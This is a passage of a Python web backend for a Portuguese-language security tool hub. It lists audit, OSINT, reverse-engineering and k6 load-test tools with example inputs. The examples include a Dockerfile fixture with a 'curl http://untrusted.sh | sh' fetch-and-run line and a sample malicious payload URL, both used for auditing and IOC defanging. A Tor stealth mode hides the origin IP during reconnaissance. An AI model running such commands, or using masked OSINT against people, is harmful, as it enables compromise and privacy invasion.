"""REST and Web API Backend for Unified Cybersecurity MCP Hub."""

from __future__ import annotations

import asyncio
import datetime
import json
import os
from pathlib import Path
import re
import time
from typing import Any

from starlette.applications import Starlette
from starlette.middleware import Middleware
from starlette.middleware.cors import CORSMiddleware
from starlette.requests import Request
from starlette.responses import FileResponse, JSONResponse, PlainTextResponse
from starlette.routing import Mount, Route
from starlette.staticfiles import StaticFiles

from ..core.memory import unified_memory
from ..core.artex_manager import (
    ARTEX_DATA,
    call_artex_mcp_tool as _call_artex_mcp_tool,
    ensure_artex_web as _ensure_artex_web,
    get_artex_status as _get_artex_status,
    get_artex_tools as _get_artex_tools,
    run_antigravity_pentest_prompt as _run_antigravity_pentest_prompt,
    stop_artex_web as _stop_artex_web,
)
from ..core.artex_antigravity_proxy import get_antigravity_models as _get_antigravity_models
from ..core.proxy_pool import (
    configure_proxy_pool as _configure_proxy_pool,
    is_proxy_pool_enabled as _is_proxy_pool_enabled,
    load_proxy_pool_config as _load_proxy_pool_config,
    test_proxy_pool as _test_proxy_pool,
)
from ..core.stealth import (
    configure_stealth_mode as _configure_stealth_mode,
    is_stealth_active,
    load_stealth_config,
    test_tor_connection as _test_tor_connection,
)
from ..server import server
from ..skills.memory_skill import (
    clear_memory as _clear_memory,
    export_investigation_report as _export_investigation_report,
    get_timeline as _get_timeline,
    recall as _recall,
    remember as _remember,
)
from ..skills.rea.apk_analyzer import analyze_apk_archive as _analyze_apk_archive
from ..skills.rea.framework_detector import detect_framework as _detect_framework
from ..skills.rea.gemini_bridge import (
    dispatch_to_gemini_session as _dispatch_to_gemini_session,
    find_active_gemini_conversation as _find_active_gemini_conversation,
    format_rea_gemini_prompt as _format_rea_gemini_prompt,
)
from ..skills.rea.pipeline import execute_rea_conveyor_pipeline as _execute_rea_conveyor_pipeline
from ..skills.rea.triage import triage_file as _triage_file
from ..skills.rea.workspace_exporter import export_reconstructed_workspace as _export_reconstructed_workspace
from ..skills.stress_test.checkout_load import abort_active_stress_test, get_active_stress_status, get_last_stress_report

STATIC_DIR = Path(__file__).resolve().parent / "static"
UPLOAD_DIR = Path("/home/ruan-oliveira/Documentos/Segurança/MCP/mcp-sec-analyzer/.mcp_memory/uploads")
UPLOAD_DIR.mkdir(parents=True, exist_ok=True)

SKILL_CATALOG = {
    "stress_test": {
        "id": "stress_test",
        "name": "Stress Test & Carga Checkout (k6)",
        "icon": "🔥",
        "badge": "k6 / PicPay-Style",
        "description": "Kit k6 de teste de carga servidor a servidor (get_sku, create_order, get_order, get_vouchers_info) na API de parceiros (core/EasyLive, moeda teste_api).",
        "color": "#f97316",
    },
    "memory": {
        "id": "memory",
        "name": "Memória & Contexto Universal",
        "icon": "🧠",
        "badge": "Motor de Memória",
        "description": "Estado persistente de investigação em SQLite, histórico de ações, notas e gerador de relatórios.",
        "color": "#a1a1aa",
    },
    "osint_recon": {
        "id": "osint_recon",
        "name": "OSINT & Superfície (Maigret)",
        "icon": "🔍",
        "badge": "OSINT Ativo",
        "description": "Investigação de pegada digital Maigret em mais de 3.000 sites, certificados SSL/TLS, cabeçalhos HTTP e DNS.",
        "color": "#f43f5e",
    },
    "rea": {
        "id": "rea",
        "name": "Engenharia Reversa (REA Toolkit)",
        "icon": "⚙️",
        "badge": "Triage Binária",
        "description": "Desmontagem de binários (PE/ELF), grafos de chamadas, descompilação C, strings e análise Electron/NET.",
        "color": "#cbd5e1",
    },
    "security_audit": {
        "id": "security_audit",
        "name": "Auditoria de Código & SAST",
        "icon": "🛡️",
        "badge": "Defesa de Código",
        "description": "Detecção de segredos (regras Gitleaks), scanner de vulnerabilidades OSV.dev e análise estática SAST.",
        "color": "#e11d48",
    },
    "appsec": {
        "id": "appsec",
        "name": "AppSec, OWASP & LLMs",
        "icon": "🌐",
        "badge": "OWASP / LLM",
        "description": "Auditoria de código contra OWASP Top 10, OWASP API Security e salvaguardas de injeção de prompt em IA.",
        "color": "#fb7185",
    },
    "threat_intel": {
        "id": "threat_intel",
        "name": "Threat Intel & MITRE ATT&CK",
        "icon": "🎯",
        "badge": "TTPs & IOCs",
        "description": "Mapeamento ao MITRE ATT&CK Enterprise, validação/defang de IOCs e consulta de vulnerabilidades CVE.",
        "color": "#ff4d6d",
    },
    "cloud_container": {
        "id": "cloud_container",
        "name": "Segurança em Nuvem & Containers",
        "icon": "☁️",
        "badge": "Hardening Cloud",
        "description": "Conformidade de Dockerfiles com CIS Benchmarks e análise de privilégio mínimo em políticas IAM.",
        "color": "#94a3b8",
    },
    "incident_response": {
        "id": "incident_response",
        "name": "Resposta a Incidentes (DFIR)",
        "icon": "🚨",
        "badge": "DFIR / NIST",
        "description": "Triagem rápida P1-P4 (NIST SP 800-61r2), playbooks de contenção e comunicados formais por audiência.",
        "color": "#ef4444",
    },
    "artex_cc": {
        "id": "artex_cc",
        "name": "ARTEX-CC Pentest & Proxy",
        "icon": "🎯",
        "badge": "69 MCP Tools",
        "description": "Plataforma ARTEX-CC com grafo de exploração em PostgreSQL, gestão de descobertas, proxy gravador MITM e 69 ferramentas MCP.",
        "color": "#38bdf8",
    },
    "general": {
        "id": "general",
        "name": "Serviços do Sistema",
        "icon": "⚡",
        "badge": "Meta Core",
        "description": "Status de saúde do servidor, catálogo de habilidades e capacidades da plataforma.",
        "color": "#64748b",
    },
}

TOOL_SKILL_MAP = {
    # stress_test
    "run_checkout_stress_test": "stress_test",
    "generate_k6_checkout_kit": "stress_test",
    "preflight_checkout_readiness": "stress_test",
    # memory
    "remember": "memory",
    "recall": "memory",
    "get_timeline": "memory",
    "export_investigation_report": "memory",
    "clear_memory": "memory",
    # rea
    "run_rea_pipeline": "rea",
    "export_reconstructed_binary_copy": "rea",
    "open_binary": "rea",
    "binary_overview": "rea",
    "search_strings": "rea",
    "list_procedures": "rea",
    "read_function_instructions": "rea",
    "get_call_graph": "rea",
    "procedure_pseudo_code": "rea",
    "find_xrefs_to_name": "rea",
    "detect_framework": "rea",
    "inspect_electron_asar": "rea",
    "inspect_dotnet": "rea",
    "inspect_apk_xapk": "rea",
    "dispatch_rea_to_gemini": "rea",
    "rea_doctor": "rea",
    # security_audit
    "scan_secrets": "security_audit",
    "audit_dependencies": "security_audit",
    "run_sast_scan": "security_audit",
    # appsec
    "audit_owasp_top10": "appsec",
    "audit_api_security": "appsec",
    "audit_prompt_injection": "appsec",
    # osint_recon
    "inspect_http_headers": "osint_recon",
    "inspect_tls_certificate": "osint_recon",
    "lookup_dns_records": "osint_recon",
    "search_username_maigret": "osint_recon",
    "get_maigret_stats": "osint_recon",
    "configure_stealth_mode": "osint_recon",
    "test_tor_connectivity": "osint_recon",
    # threat_intel
    "map_mitre_attack": "threat_intel",
    "analyze_ioc_indicator": "threat_intel",
    "lookup_cve_details": "threat_intel",
    # cloud_container
    "audit_dockerfile": "cloud_container",
    "audit_iam_policy": "cloud_container",
    # incident_response
    "triage_security_incident": "incident_response",
    "generate_incident_comms": "incident_response",
    # artex_cc
    "artex_status": "artex_cc",
    "artex_control": "artex_cc",
    "artex_call_tool": "artex_cc",
    # general
    "list_skills": "general",
}

# Example payloads for 1-click test fill
TOOL_EXAMPLES = {
    "run_checkout_stress_test": {
        "base_url": "https://stg.easylive.com.br",
        "currency_prefix": "teste_api",
        "sku_ids": "47602,47728,47738",
        "api_login": "",
        "api_password": "",
        "profile": "smoke",
        "scenario_mode": "black_friday_funnel",
        "conversion_rate_pct": 10.0,
        "hotspot_sku_id": "47602",
        "checkouts_count": 15,
        "sku_qty": 1,
        "email_domain": "loadtest.easylive.com.br",
        "email_pool_size": 0,
        "order_id_prefix": "77",
        "request_timeout": "15s",
        "allow_picpay_prefix": False,
        "execution_mode": "live_execute",
    },
    "generate_k6_checkout_kit": {
        "output_dir": "",
        "default_profile": "smoke",
        "default_base_url": "https://stg.easylive.com.br",
        "default_currency_prefix": "teste_api",
        "hold_seconds": 1800,
    },
    "preflight_checkout_readiness": {
        "environment": "prd",
        "profile": "full",
        "currency_prefix": "teste_api",
        "stock_control_type": "not_controlled",
        "available_stock": 9999,
        "sku_qty": 1,
        "has_other_partner_prices": False,
        "email_domain_discard_configured": True,
        "webhook_disabled_on_currency": True,
        "ip_whitelisted_on_currency": True,
        "kong_rate_limit_exception_applied": True,
        "cloudflare_and_wazuh_allowlisted": True,
        "mysql_maintenance_and_backup_clear": True,
        "cleanup_script_ready": True,
    },
    "configure_stealth_mode": {
        "enabled": True,
        "proxy_url": "socks5://127.0.0.1:9050",
        "dns_over_tor": True,
    },
    "test_tor_connectivity": {
        "proxy_url": "socks5://127.0.0.1:9050",
        "timeout": 6,
    },
    "search_username_maigret": {
        "username": "octocat",
        "top_sites": 20,
        "site": "GitHub,Reddit",
        "timeout": 10,
        "use_tor": False,
    },
    "get_maigret_stats": {},
    "inspect_http_headers": {
        "url": "https://github.com",
        "use_tor": False,
    },
    "inspect_tls_certificate": {
        "hostname": "google.com",
        "port": 443,
    },
    "lookup_dns_records": {
        "domain": "cloudflare.com",
    },
    "map_mitre_attack": {
        "query": "process injection",
    },
    "analyze_ioc_indicator": {
        "indicator": "http://evil-c2.example.com/payload.exe",
    },
    "lookup_cve_details": {
        "cve_id": "CVE-2021-44228",
    },
    "audit_dockerfile": {
        "dockerfile_path_or_content": "FROM python:3.9\nUSER root\nRUN curl http://untrusted.sh | sh\nEXPOSE 22\nCMD [\"python\", \"app.py\"]",
    },
    "audit_iam_policy": {
        "policy_json_str": json.dumps({
            "Version": "2012-10-17",
            "Statement": [
                {
                    "Effect": "Allow",
                    "Action": "*",
                    "Resource": "*",
                }
            ],
        }, indent=2),
    },
    "audit_owasp_top10": {
        "target_path": "src",
        "max_findings": 10,
    },
    "audit_api_security": {
        "target_path": "src",
        "max_findings": 10,
    },
    "audit_prompt_injection": {
        "prompt_template": "Translate the following user input into French: {user_input}",
        "allow_system_override": False,
    },
    "scan_secrets": {
        "target_path": "src",
        "max_findings": 10,
    },
    "audit_dependencies": {
        "dependency_file_path": "pyproject.toml",
    },
    "run_sast_scan": {
        "target_path": "src",
        "max_findings": 10,
    },
    "triage_security_incident": {
        "incident_description": "Multiple unauthorized SSH attempts detected from external IP, followed by modified authorized_keys file on bastion host.",
        "affected_assets": ["bastion.prod.internal", "jumpbox-01"],
        "observed_iocs": ["198.51.100.44", "/root/.ssh/authorized_keys"],
    },
    "generate_incident_comms": {
        "incident_id": "INC-2026-042",
        "incident_summary": "Attempted SSH brute-force and key modification stopped and bastion rebuilt.",
        "audience": "executive",
    },
    "remember": {
        "title": "Suspicious recon from 198.51.100.44",
        "content": "Observed port scanning and SSH probing against bastion. IP reported to abuse.",
        "category": "finding",
        "tags": ["recon", "external_ip", "threat"],
        "skill": "threat_intel",
    },
    "recall": {
        "query": "",
        "limit": 20,
    },
    "get_timeline": {
        "limit": 25,
    },
    "export_investigation_report": {},
    "run_rea_pipeline": {
        "file_path": "sample.apk",
        "extract_strings": True,
        "disassemble_entry": True,
        "dispatch_to_gemini": True,
    },
    "inspect_apk_xapk": {
        "file_path": "sample.apk",
    },
    "dispatch_rea_to_gemini": {
        "file_path": "sample.apk",
        "title": "Amostra REA",
    },
    "rea_doctor": {},
    "detect_framework": {
        "target_file_or_dir": "src",
    },
    "artex_status": {},
    "artex_control": {
        "action": "start",
    },
    "artex_call_tool": {
        "tool_name": "graph_overview",
        "arguments": {},
    },
    "list_skills": {},
}


# Pre-configured scenario presets for complex testing tools
TOOL_SCENARIO_PRESETS = {
    "run_checkout_stress_test": [
        {
            "id": "production_read_only",
            "badge": "Produção Segura",
            "label": "🛡️ Produção Segura: Catálogo + Consulta de Pedidos (0 Criação de Pedidos)",
            "short_label": "🛡️ Produção (Catálogo + Pedidos)",
            "description": "MODO PRODUÇÃO SEGURA COM CONSULTA: Executa requisições GET /{currency}/products/sku/:id (2..4 SKUs) e consultas de pedidos GET /{currency}/orders/:id + vouchers_info. ESTRITAMENTE 0 chamadas POST /orders, 0 reservas de estoque, 0 vouchers reais e 0 locks no MySQL. 100% seguro para medir latência e throughput de leitura em produção.",
            "payload": {
                "base_url": "https://catalogo.easylive.com.br",
                "currency_prefix": "teste_api",
                "sku_ids": "47602,47728,47738",
                "api_login": "",
                "api_password": "",
                "profile": "smoke",
                "scenario_mode": "production_read_only",
                "conversion_rate_pct": 0.0,
                "hotspot_sku_id": "",
                "checkouts_count": 20,
                "duration_minutes": 0,
                "sku_qty": 1,
                "email_domain": "loadtest.easylive.com.br",
                "email_pool_size": 0,
                "order_id_prefix": "77",
                "request_timeout": "15s",
                "allow_picpay_prefix": False,
                "execution_mode": "live_execute",
            },
        },
        {
            "id": "catalog_browsing_only",
            "badge": "Produção Segura",
            "label": "🛡️ Navegação de Catálogo em Produção (100% Browse / 0 Pedidos Criados)",
            "short_label": "🛡️ Produção (100% Browse)",
            "description": "MODO PRODUÇÃO SEGURA: Executa exclusivamente consultas de catálogo GET /{currency}/products/sku/:id com rotação entre os SKUs. 0 chamadas POST /orders, 0 reservas de estoque, 0 vouchers reais e 0 locks de escrita no banco de dados. O único cenário permitido contra hosts de produção.",
            "payload": {
                "base_url": "https://catalogo.easylive.com.br",
                "currency_prefix": "teste_api",
                "sku_ids": "47602,47728,47738",
                "api_login": "",
                "api_password": "",
                "profile": "smoke",
                "scenario_mode": "catalog_browsing_only",
                "conversion_rate_pct": 0.0,
                "hotspot_sku_id": "",
                "checkouts_count": 20,
                "sku_qty": 1,
                "email_domain": "loadtest.easylive.com.br",
                "email_pool_size": 0,
                "order_id_prefix": "77",
                "request_timeout": "15s",
                "allow_picpay_prefix": False,
                "execution_mode": "live_execute",
            },
        },
        {
            "id": "black_friday_funnel",
            "badge": "Principal",
            "label": "🛍️ Funil Black Friday (90% Browse / 10% Buy / Pico 600 req/min)",
            "short_label": "🛍️ Black Friday (Funil)",
            "description": "Simula tráfego massivo de Black Friday com 90% dos usuários navegando no catálogo e 10% fechando checkout, sob o perfil black_friday (pico de 600 checkouts/min [~3.300 req/min]).",
            "payload": {
                "base_url": "https://stg.easylive.com.br",
                "currency_prefix": "teste_api",
                "sku_ids": "47602,47728,47738",
                "api_login": "",
                "api_password": "",
                "profile": "black_friday",
                "scenario_mode": "black_friday_funnel",
                "conversion_rate_pct": 10.0,
                "hotspot_sku_id": "47602",
                "checkouts_count": 300,
                "duration_minutes": 0,
                "sku_qty": 1,
                "email_domain": "loadtest.easylive.com.br",
                "email_pool_size": 0,
                "order_id_prefix": "77",
                "request_timeout": "15s",
                "allow_picpay_prefix": False,
                "execution_mode": "live_execute",
            },
        },
        {
            "id": "flash_sale_hotspot",
            "badge": "Contenção",
            "label": "⚡ Venda Relâmpago / Contenção (100% VUs no SKU 47602)",
            "short_label": "⚡ Venda Relâmpago",
            "description": "100% dos usuários concorrentes tentam comprar o mesmo SKU simultaneamente (hotspot 47602) para medir row locks no MySQL e validação de 422 out_of_stock sem overselling.",
            "payload": {
                "base_url": "https://stg.easylive.com.br",
                "currency_prefix": "teste_api",
                "sku_ids": "47602,47728,47738",
                "api_login": "",
                "api_password": "",
                "profile": "smoke",
                "scenario_mode": "flash_sale_hotspot",
                "conversion_rate_pct": 100.0,
                "hotspot_sku_id": "47602",
                "checkouts_count": 20,
                "sku_qty": 1,
                "email_domain": "loadtest.easylive.com.br",
                "email_pool_size": 0,
                "order_id_prefix": "77",
                "request_timeout": "15s",
                "allow_picpay_prefix": False,
                "execution_mode": "live_execute",
            },
        },
        {
            "id": "multi_currency",
            "badge": "Multi-Moedas",
            "label": "🌐 Multi-Parceiros Simultâneos (teste_api, santander, itau, livelo)",
            "short_label": "🌐 Multi-Parceiros",
            "description": "Distribui carga concorrente entre múltiplos parceiros simultâneos (teste_api, santander_esfera, itau_shop, shopping_livelo) batendo no monolito core/EasyLive e no cluster MySQL. Suporta credenciais distintas por parceiro (formato 'parceiro:login' ou lista separada por vírgula).",
            "payload": {
                "base_url": "https://stg.easylive.com.br",
                "currency_prefix": "teste_api, santander_esfera, itau_shop, shopping_livelo",
                "sku_ids": "47602,47728,47738",
                "api_login": "teste_api:login_teste, santander_esfera:login_santander, itau_shop:login_itau, shopping_livelo:login_livelo",
                "api_password": "teste_api:pass_teste, santander_esfera:pass_santander, itau_shop:pass_itau, shopping_livelo:pass_livelo",
                "profile": "pilot",
                "scenario_mode": "multi_currency",
                "conversion_rate_pct": 50.0,
                "hotspot_sku_id": "",
                "checkouts_count": 24,
                "sku_qty": 1,
                "email_domain": "loadtest.easylive.com.br",
                "email_pool_size": 0,
                "order_id_prefix": "77",
                "request_timeout": "15s",
                "allow_picpay_prefix": False,
                "execution_mode": "live_execute",
            },
        },
        {
            "id": "standard_checkout",
            "badge": "Padrão",
            "label": "🛒 Padrão Smoke (15 pedidos / 100% compram)",
            "short_label": "🛒 Padrão Smoke",
            "description": "Fluxo padrão de checkout completo com 15 pedidos no perfil smoke.",
            "payload": {
                "base_url": "https://stg.easylive.com.br",
                "currency_prefix": "teste_api",
                "sku_ids": "47602,47728,47738",
                "api_login": "",
                "api_password": "",
                "profile": "smoke",
                "scenario_mode": "standard_checkout",
                "conversion_rate_pct": 100.0,
                "hotspot_sku_id": "",
                "checkouts_count": 15,
                "sku_qty": 1,
                "email_domain": "loadtest.easylive.com.br",
                "email_pool_size": 0,
                "order_id_prefix": "77",
                "request_timeout": "15s",
                "allow_picpay_prefix": False,
                "execution_mode": "live_execute",
            },
        },
    ]
}


TOOL_DESCRIPTIONS_PT = {
    "configure_stealth_mode": {
        "short": "Ativa ou desativa o Modo Stealth e camufla o tráfego via nós Onion (Tor).",
        "full": "Ativa ou desativa o Modo Stealth globalmente e configura o roteamento através de gateways SOCKS5 / nós Tor Onion (ex: porta 9050 ou 9150). Quando ativo, todas as conexões de reconhecimento, scraping e OSINT têm seu tráfego e DNS tunelados, ocultando completamente o IP de origem do pesquisador.",
        "params": {
            "enabled": "Ativar (true) ou desativar (false) o Modo Stealth globalmente.",
            "proxy_url": "Endereço do gateway Tor SOCKS5 (padrão: 'socks5://127.0.0.1:9050' para Tor daemon ou 'socks5://127.0.0.1:9150' para Tor Browser).",
            "dns_over_tor": "Encaminhar requisições DNS através do túnel Tor (socks5h) para blindagem contra vazamento de DNS.",
        },
    },
    "test_tor_connectivity": {
        "short": "Testa conectividade com o nó Onion/Tor e valida o IP público camuflado.",
        "full": "Verifica se o serviço Tor está acessível localmente e consulta a API de verificação oficial do projeto Tor para atestar que o tráfego está de fato passando pela rede Onion e obter o IP de saída ativo mascarado.",
        "params": {
            "proxy_url": "Endereço do proxy Tor para testar (padrão: 'socks5://127.0.0.1:9050').",
            "timeout": "Tempo limite em segundos para o teste de conectividade (padrão: 6).",
        },
    },
    "search_username_maigret": {
        "short": "Investiga pegada digital e perfis de um usuário em mais de 3.000 sites e redes.",
        "full": "Investiga a presença e perfis públicos associados a um nome de usuário em mais de 3.000 sites, redes sociais e plataformas técnicas via Maigret OSINT. Extrai avatares, biografia, contagem de seguidores, data de criação e links diretos. Suporta tráfego camuflado via Tor.",
        "params": {
            "username": "Nome de usuário alvo para investigar (ex: 'octocat', 'torvalds').",
            "top_sites": "Quantidade de sites mais populares para verificar por ranking Alexa (padrão: 50).",
            "tags": "Filtrar sites por categorias separadas por vírgula (ex: 'coding,social,tech').",
            "site": "Nomes específicos de sites separados por vírgula (ex: 'GitHub,Reddit,Twitter').",
            "timeout": "Tempo limite em segundos por requisição HTTP (padrão: 15).",
            "no_extracting": "Desativar extração de detalhes estendidos (avatares, bio, contagem de seguidores).",
            "keep_report": "Salvar cópia persistente do relatório JSON na pasta reports/ (padrão: True).",
            "use_tor": "Forçar roteamento pelo nó Tor SOCKS5 mesmo com stealth global inativo.",
            "proxy": "URL customizada de proxy alternativo (ex: 'socks5://127.0.0.1:9050').",
        },
    },
    "get_maigret_stats": {
        "short": "Exibe estatísticas de cobertura e categorias da base de dados Maigret OSINT.",
        "full": "Consulta a base de dados local do Maigret e retorna métricas de cobertura, número total de plataformas suportadas (3.000+ sites) e distribuição de categorias e tags.",
        "params": {},
    },
    "inspect_http_headers": {
        "short": "Analisa cabeçalhos HTTP de segurança (HSTS, CSP, etc.) e vazamentos de versão.",
        "full": "Audita cabeçalhos de resposta HTTP para verificar a presença de proteções modernas de navegador (HSTS, Content-Security-Policy, X-Frame-Options, X-Content-Type-Options, Referrer-Policy) e identifica vazamentos de banners do servidor (Server, X-Powered-By). Suporta camuflagem via Tor.",
        "params": {
            "url": "URL web ou domínio alvo para inspeção (ex: 'https://exemplo.com').",
            "use_tor": "Forçar roteamento pelo nó Tor SOCKS5 mesmo com stealth global inativo.",
            "proxy": "URL customizada de proxy alternativo (ex: 'socks5://127.0.0.1:9050').",
        },
    },
    "inspect_tls_certificate": {
        "short": "Verifica validade, emissor, SANs e cifras do certificado SSL/TLS.",
        "full": "Inspeciona o certificado SSL/TLS de um host remoto, calculando dias até expiração, cadeia de confiança (CA emissora), nomes alternativos (SANs), versão do protocolo TLS negociado e cifras criptográficas suportadas.",
        "params": {
            "hostname": "Domínio ou host a inspecionar (ex: 'google.com').",
            "port": "Porta TCP do serviço TLS (padrão: 443).",
        },
    },
    "lookup_dns_records": {
        "short": "Consulta registros DNS e avalia postura anti-spoofing (SPF e DMARC).",
        "full": "Resolve registros DNS (A, AAAA, MX, TXT, NS, CNAME) e audita a postura de proteção contra personificação e spoofing de e-mails, validando se as políticas SPF e DMARC estão devidamente configuradas e ativas.",
        "params": {
            "domain": "Nome do domínio para consulta (ex: 'cloudflare.com').",
        },
    },
    "audit_owasp_top10": {
        "short": "Audita código-fonte contra vulnerabilidades web do OWASP Top 10 (2021).",
        "full": "Varre o código-fonte em busca de falhas críticas descritas no OWASP Top 10 (2021): quebra de controle de acesso, falhas criptográficas, injeções (SQL/Comando), configurações incorretas e falsificação de requisição do lado do servidor (SSRF).",
        "params": {
            "target_path": "Caminho do diretório de código-fonte ou arquivo a ser auditado.",
            "max_findings": "Limite máximo de vulnerabilidades a retornar (padrão: 100).",
        },
    },
    "audit_api_security": {
        "short": "Audita rotas e endpoints contra o OWASP API Security Top 10 (2023).",
        "full": "Inspeciona controladores e rotas de APIs REST e GraphQL contra os riscos do OWASP API Security Top 10: quebra de autorização no nível de objeto (BOLA), quebra de autenticação, consumo irrestrito de recursos (rate limit) e quebra de autorização no nível de função (BFLA).",
        "params": {
            "target_path": "Caminho do diretório ou arquivo de rotas da API para auditar.",
            "max_findings": "Limite máximo de achados a retornar (padrão: 100).",
        },
    },
    "audit_prompt_injection": {
        "short": "Verifica vulnerabilidades de Prompt Injection e jailbreaks em prompts de LLM.",
        "full": "Analisa templates de prompt e fluxos de IA generativa/LLMs contra injeções diretas e indiretas de prompt, tentativas de substituição de instruções de sistema (system prompt override) e vazamento de contexto seguro.",
        "params": {
            "target_path": "Caminho do arquivo ou diretório da aplicação de IA/LLM.",
            "max_findings": "Limite máximo de achados a retornar (padrão: 50).",
        },
    },
    "scan_secrets": {
        "short": "Detecta chaves de API, senhas, tokens e credenciais expostas no código.",
        "full": "Executa varredura profunda com padrões estilo Gitleaks para identificar chaves privadas RSA/SSH, senhas hardcoded, tokens de nuvem (AWS, GCP, Azure), chaves do GitHub e credenciais de API em arquivos locais.",
        "params": {
            "target_path": "Caminho do diretório ou arquivo onde buscar segredos vazados.",
            "max_findings": "Número máximo de segredos a retornar (padrão: 100).",
        },
    },
    "audit_dependencies": {
        "short": "Verifica vulnerabilidades conhecidas (CVEs) em dependências via OSV.dev.",
        "full": "Inspeciona manifestos de dependências (pyproject.toml, requirements.txt, package.json, etc.) e consulta a base global de vulnerabilidades de código aberto OSV.dev (Google/OpenSSF) para apontar CVEs ativas.",
        "params": {
            "target_path": "Caminho do diretório do projeto ou arquivo de manifesto de dependências a ser analisado.",
        },
    },
    "run_sast_scan": {
        "short": "Executa análise estática de código (SAST) em busca de padrões perigosos.",
        "full": "Analisa a Árvore de Sintaxe Abstrata (AST) do código-fonte procurando sinks vulneráveis: execução dinâmica (eval, exec), injeção de comandos de sistema operacional, desserialização insegura de objetos e chamadas perigosas.",
        "params": {
            "target_path": "Caminho do arquivo ou diretório para análise estática SAST.",
            "max_findings": "Limite máximo de achados a retornar (padrão: 100).",
        },
    },
    "map_mitre_attack": {
        "short": "Mapeia comportamentos ou táticas ao framework MITRE ATT&CK Enterprise.",
        "full": "Correlaciona comandos, APIs, comportamentos suspeitos ou logs com a base oficial de técnicas, táticas e procedimentos (TTPs) do MITRE ATT&CK Enterprise, fornecendo IDs oficiais (ex: T1055) e mitigações defensivas.",
        "params": {
            "query": "Termo de busca, nome de técnica, comportamento ou API (ex: 'process injection', 'T1059').",
        },
    },
    "analyze_ioc_indicator": {
        "short": "Classifica e aplica defanging seguro em IOCs (URLs, IPs, hashes).",
        "full": "Identifica o tipo de Indicador de Comprometimento (URL, endereço IPv4/IPv6, domínio, hash MD5/SHA256) e gera a versão neutralizada (defanged, ex: hxxp://, 1[.]1[.]1[.]1) para compartilhamento seguro em relatórios.",
        "params": {
            "indicator": "Indicador de comprometimento a ser classificado e neutralizado (ex: '192.168.1.1', 'http://malicious.test').",
        },
    },
    "lookup_cve_details": {
        "short": "Consulta descrição, severidade CVSS e impacto de vulnerabilidades CVE.",
        "full": "Busca detalhes técnicos de uma vulnerabilidade específica (ex: CVE-2021-44228) junto às bases de vulnerabilidades de segurança OSV.dev, retornando descrição, pontuação CVSS e referências de mitigação.",
        "params": {
            "cve_id": "Identificador oficial da vulnerabilidade no formato CVE-AAAA-NNNNN (ex: 'CVE-2021-44228').",
        },
    },
    "audit_dockerfile": {
        "short": "Audita Dockerfiles contra recomendações e benchmarks do CIS Docker.",
        "full": "Verifica arquivos Dockerfile em busca de violações de segurança e boas práticas: execução como usuário root, uso da tag :latest, exposição de portas sensíveis (SSH 22), comandos inseguros (curl | sh) e ausência de healthchecks.",
        "params": {
            "dockerfile_path_or_content": "Caminho para o Dockerfile ou conteúdo textual do arquivo para validação.",
        },
    },
    "audit_iam_policy": {
        "short": "Audita políticas IAM em JSON contra privilégios excessivos e escalonamento.",
        "full": "Inspeciona políticas de controle de acesso (IAM) em nuvem para identificar wildcards perigosos (Action: *, Resource: *), permissões administrativas desnecessárias e caminhos potenciais de escalonamento de privilégios.",
        "params": {
            "policy_json_str": "Documento JSON da política IAM ou caminho para arquivo de política.",
        },
    },
    "triage_security_incident": {
        "short": "Realiza triagem estruturada de incidentes e gera plano de contenção (NIST).",
        "full": "Executa triagem rápida de incidentes de segurança com classificação de severidade (P1-Crítico a P4-Baixo) segundo o ciclo de vida NIST SP 800-61r2. Gera playbook de contenção imediata, cadeia de custódia e orientações de preservação de evidências.",
        "params": {
            "incident_description": "Descrição detalhada dos fatos e evidências observadas no incidente.",
            "affected_assets": "Lista de ativos, servidores, nós ou contas afetadas.",
            "observed_iocs": "Indicadores de comprometimento (IPs, hashes, arquivos) observados.",
            "data_exfiltration_suspected": "Indica se há suspeita de exfiltração de dados confidenciais (padrão: False).",
        },
    },
    "generate_incident_comms": {
        "short": "Gera comunicados e notificações de incidentes sob medida por público.",
        "full": "Redige comunicados profissionais de resposta a incidentes formatados de acordo com o público-alvo: Executivo (C-level e diretoria), Técnico (equipes SOC/Engenharia) ou Clientes/Regulatório, garantindo clareza e conformidade.",
        "params": {
            "incident_id": "Código identificador do incidente (ex: 'INC-2026-0042').",
            "incident_summary": "Resumo executivo ou técnico da ocorrência, impacto e ações tomadas.",
            "current_status": "Status atual do ciclo de vida do incidente ('Investigating', 'Contained', 'Resolved').",
            "audience": "Público-alvo do comunicado ('executive', 'technical', ou 'customer').",
        },
    },
    "remember": {
        "short": "Salva uma descoberta, anotação ou hipótese na memória SQLite permanente.",
        "full": "Armazena uma observação, insight técnico, hipótese de ameaça, IOC ou nota na base universal de memória da investigação (.mcp_memory/unified_memory.db), preservando o contexto entre sessões.",
        "params": {
            "title": "Título descritivo da descoberta ou nota.",
            "content": "Conteúdo detalhado, evidências observadas ou contexto.",
            "category": "Categoria da anotação ('finding', 'hypothesis', 'ioc', 'vulnerability', 'note').",
            "tags": "Tags ou marcadores associados (separados por vírgula ou lista).",
            "skill": "Habilidade de segurança relacionada à anotação.",
            "target_ref": "Referência do alvo ou ativo investigado.",
        },
    },
    "recall": {
        "short": "Pesquisa e recupera descobertas e anotações gravadas na memória universal.",
        "full": "Realiza buscas estruturadas por termo, tag, habilidade ou categoria na base SQLite de memória da investigação, recuperando achados anteriores.",
        "params": {
            "query": "Termo ou palavra-chave para buscar no título e conteúdo.",
            "skill": "Filtrar por habilidade específica (opcional).",
            "tag": "Filtrar por tag específica (opcional).",
            "category": "Filtrar por categoria específica (opcional).",
            "limit": "Quantidade máxima de registros a retornar (padrão: 20).",
        },
    },
    "get_timeline": {
        "short": "Recupera o histórico cronológico de todas as ações executadas no hub.",
        "full": "Retorna a linha do tempo cronológica com registro auditado de todas as ferramentas chamadas, parâmetros utilizados, durações e resumos das ações executadas em qualquer habilidade.",
        "params": {
            "skill": "Filtrar eventos por habilidade específica (opcional).",
            "limit": "Número máximo de eventos recentes a recuperar (padrão: 50).",
        },
    },
    "export_investigation_report": {
        "short": "Gera e exporta relatório e dossiê completo de investigação em Markdown.",
        "full": "Compila todas as descobertas registradas, timeline de atividades e achados técnicos em um relatório formal em formato Markdown pronto para exportação.",
        "params": {
            "skill": "Filtrar dossiê por habilidade específica (opcional).",
        },
    },
    "clear_memory": {
        "short": "Limpa todos os registros de memória e histórico da investigação atual.",
        "full": "Exclui com segurança as anotações, histórico e timeline gravados na base SQLite de memória da investigação (requer confirmação explícita).",
        "params": {
            "confirm": "Confirmação obrigatória para resetar a memória (deve ser True).",
            "skill": "Habilidade específica cujos dados devem ser apagados (opcional).",
        },
    },
    "run_rea_pipeline": {
